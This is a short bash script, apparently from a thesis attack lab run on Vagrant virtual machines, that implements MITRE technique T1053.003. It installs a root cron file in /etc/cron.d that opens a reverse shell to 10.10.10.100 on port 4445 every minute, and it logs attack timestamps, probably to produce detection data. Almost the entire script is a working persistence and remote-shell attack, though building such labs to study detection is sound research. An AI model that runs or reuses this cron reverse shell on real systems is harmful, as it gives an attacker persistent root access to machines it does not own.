#!/usr/bin/env bash
# T-07 (T1053.003): tarea cron con reverse shell periódica.
# RECONSTRUIDO (docs/bitacora.md:1016 describe el patrón, no el contenido
# exacto del fichero). Idempotente: borra el fichero anterior si existe.
# Vector local en victima-linux: se valida la IP fija de la propia VM.
set -euo pipefail
source /vagrant-attacks/lib.sh
guardar_destino "10.10.10.22"

RUTA=/etc/cron.d/tfm-persist
sudo rm -f "$RUTA"

echo "t_attack=$(date -u -Is)"
sudo tee "$RUTA" > /dev/null << 'CRON'
* * * * * root /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.100/4445 0>&1' 2>/dev/null
CRON
echo "fin=$(date -u -Is)"
